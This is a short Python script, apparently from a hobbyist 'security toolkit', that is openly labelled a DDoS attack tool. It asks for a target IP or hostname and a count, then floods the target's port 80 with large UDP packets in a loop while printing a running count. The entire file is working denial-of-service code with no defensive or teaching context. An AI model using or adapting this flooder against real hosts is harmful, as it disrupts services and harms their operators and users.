#!/usr/bin/python
'''Created by Bl4ck-H4ck3r'''

import sys , os
import time
from datetime import datetime
from socket import *
from colorama import init


BLUE = '\033[34m'
GREEN = '\033[92m'
RED = '\033[31m'
YELLOW = "\033[33m"
LINK = "\033[94m"
RESET = "\033[0;0m"

init()

def banner():
    print()
    print(BLUE+"=" * 55)
    print(RED+"             PySecToolkit - DDos Attack")
    print(BLUE+"=" * 55)
    print(RESET)

def get_target(target):
    try:
        ip = gethostbyname(target)
        return ip
    except gaierror:
        print(RED+"[-] Invalid hostname or IP."+RESET)
        return None

def ddos(ip,port,q):
    p = 0
    Message = 'Bl4ck-H4ck3r' * 2000
    time.sleep(2)
    print()
    print(GREEN+"Count of attack: "+RESET)
    while p<q:
        sock = socket(AF_INET,SOCK_DGRAM)
        sock.sendto(Message.encode(), (ip, port))
        p += 1
        print(GREEN+f"\r{p}", end="", flush=True)
    print(RESET)
    print()

def main():
    banner()
    port = 80
    while 1:
        target = input("[?] Enter target IP or hostname: ").strip()
        ip = get_target(target)
        if not target:
            return
        q = int(input("[?] Enter numbers: ").strip())
        print()
        print(LINK+f"[*] Target: {target} ({ip})"+RESET)
        print(LINK+f"[*] number of requests: {q}"+RESET)
        print(LINK+f"[*] Started at: {datetime.now()}"+RESET)
        ddos(ip,port,q)